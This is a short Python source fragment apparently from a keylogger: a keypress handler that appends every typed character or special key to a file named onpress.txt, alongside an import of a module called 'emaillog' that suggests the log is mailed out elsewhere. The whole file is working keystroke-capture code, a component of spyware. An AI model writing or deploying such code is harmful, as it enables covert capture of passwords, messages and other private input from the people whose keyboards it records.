import emaillog

# Write the key pressed into a record file
# Fires on keypress
def log_onpress_loop(key):
    with open(f'{emaillog.working_folder}/onpress.txt', 'a', encoding='utf-8') as file:
        try:
            file.write(f'{key.char}')
        except AttributeError:
            file.write(f'[{key}]')
